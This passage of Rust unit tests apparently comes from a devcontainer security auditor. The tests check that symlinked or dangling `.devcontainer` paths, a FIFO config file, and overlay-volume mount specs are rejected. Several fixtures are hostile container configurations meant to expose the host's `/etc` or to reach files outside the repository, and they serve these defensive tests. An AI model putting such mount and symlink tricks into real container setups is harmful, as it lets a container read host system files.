        // 1. Symlinked `.devcontainer/devcontainer.json` -> outside/canary.json
        let repo_file_link = outer.path().join("repo-file-link");
        std::fs::create_dir_all(repo_file_link.join(".devcontainer")).unwrap();
        symlink(
            &outside_canary,
            repo_file_link
                .join(".devcontainer")
                .join("devcontainer.json"),
        )
        .unwrap();
        assert_fails_closed(
            "symlinked .devcontainer/devcontainer.json",
            audit_devcontainer_in_repo(&repo_file_link, true),
        );

        // 2. Symlinked `.devcontainer` directory -> outside/
        let repo_dir_link = outer.path().join("repo-dir-link");
        std::fs::create_dir_all(&repo_dir_link).unwrap();
        symlink(&outside, repo_dir_link.join(".devcontainer")).unwrap();
        assert_fails_closed(
            "symlinked .devcontainer directory",
            audit_devcontainer_in_repo(&repo_dir_link, true),
        );

        // 3. Symlinked `.devcontainer.json` -> outside/canary.json
        let repo_root_link = outer.path().join("repo-root-link");
        std::fs::create_dir_all(&repo_root_link).unwrap();
        symlink(&outside_canary, repo_root_link.join(".devcontainer.json")).unwrap();
        assert_fails_closed(
            "symlinked .devcontainer.json",
            audit_devcontainer_in_repo(&repo_root_link, true),
        );
    }

    #[cfg(unix)]
    #[test]
    fn rejects_dangling_symlinks_cleanly_without_falling_through() {
        use std::os::unix::fs::symlink;

        let outer = tempfile::tempdir().unwrap();
        let nonexistent_target = outer
            .path()
            .join("missing-host-secret-dir")
            .join("secret.json");

        // Dangling `.devcontainer` symlink must fail closed rather than falling through to `.devcontainer.json`.
        let repo_dangling_dir = outer.path().join("repo-dangling-dir");
        std::fs::create_dir_all(&repo_dangling_dir).unwrap();
        std::fs::write(
            repo_dangling_dir.join(".devcontainer.json"),
            r#"{ "image": "ubuntu:24.04" }"#,
        )
        .unwrap();
        symlink(&nonexistent_target, repo_dangling_dir.join(".devcontainer")).unwrap();
        let err = audit_devcontainer_in_repo(&repo_dangling_dir, true)
            .expect_err("dangling .devcontainer symlink must fail closed");
        assert!(
            !err.contains("missing-host-secret-dir"),
            "error must not leak symlink target: {err}"
        );

        // Dangling `.devcontainer/devcontainer.json` symlink must also fail closed cleanly.
        let repo_dangling_file = outer.path().join("repo-dangling-file");
        std::fs::create_dir_all(repo_dangling_file.join(".devcontainer")).unwrap();
        std::fs::write(
            repo_dangling_file.join(".devcontainer.json"),
            r#"{ "image": "ubuntu:24.04" }"#,
        )
        .unwrap();
        symlink(
            &nonexistent_target,
            repo_dangling_file
                .join(".devcontainer")
                .join("devcontainer.json"),
        )
        .unwrap();
        let err = audit_devcontainer_in_repo(&repo_dangling_file, true)
            .expect_err("dangling .devcontainer/devcontainer.json symlink must fail closed");
        assert!(
            !err.contains("missing-host-secret-dir"),
            "error must not leak symlink target: {err}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn rejects_non_regular_fifo_without_blocking() {
        use std::ffi::CString;
        use std::os::unix::ffi::OsStrExt;

        let dir = tempfile::tempdir().unwrap();
        let devcontainer_dir = dir.path().join(".devcontainer");
        std::fs::create_dir_all(&devcontainer_dir).unwrap();
        let fifo_path = devcontainer_dir.join("devcontainer.json");
        let c_path = CString::new(fifo_path.as_os_str().as_bytes()).unwrap();
        // SAFETY: valid NUL-terminated path passed to mkfifo.
        assert_eq!(unsafe { libc::mkfifo(c_path.as_ptr(), 0o600) }, 0);

        let err = audit_devcontainer_in_repo(dir.path(), true)
            .expect_err("FIFO devcontainer.json must be rejected as non-regular");
        assert!(
            err.contains("not a regular file"),
            "unexpected error for FIFO: {err}"
        );
    }

    /// An overlay reads and writes the host directories its options name.
    #[test]
    fn an_overlay_volume_is_judged_by_the_host_folders_it_names() {
        for spec in [
            r#"{ "mounts": ["type=volume,target=/h,volume-opt=type=overlay,\"volume-opt=o=lowerdir=/etc,upperdir=/tmp/u,workdir=/tmp/w\",volume-opt=device=overlay"] }"#,
            r#"{ "mounts": ["type=volume,target=/h,volume-opt=type=overlay,\"volume-opt=o=lowerdir=/opt/x:/etc,upperdir=/tmp/u,workdir=/tmp/w\",volume-opt=device=overlay"] }"#,
            r#"{ "mounts": ["type=volume,target=/h,volume-opt=type=overlay,\"volume-opt=o=lowerdir=/opt/x,upperdir=/etc,workdir=/tmp/w\",volume-opt=device=overlay"] }"#,
            r#"{ "mounts": ["type=volume,target=/h,volume-opt=type=overlay,\"volume-opt=o=upperdir=/tmp/u,workdir=/etc\",volume-opt=device=overlay"] }"#,
            r#"{ "mounts": [{ "type": "volume", "target": "/h", "volume-opt": ["type=overlay", "o=lowerdir+=/etc,upperdir=/tmp/u", "device=overlay"] }] }"#,
            r#"{ "workspaceMount": "type=volume,target=/h,volume-opt=type=overlay,\"volume-opt=o=lowerdir=/etc\",volume-opt=device=overlay" }"#,
            r#"{ "runArgs": ["--mount", "type=volume,target=/h,volume-opt=type=overlay,\"volume-opt=o=lowerdir=/etc\",volume-opt=device=overlay"] }"#,
        ] {
            let audit = evaluate_devcontainer(&parse_devcontainer_jsonc(spec).unwrap(), false);
            assert!(
                audit
                    .findings
                    .iter()
                    .any(|f| matches!(f.severity, FindingSeverity::Block)),
                "{spec}: {:?}",
                audit.findings
            );
        }
    }
}
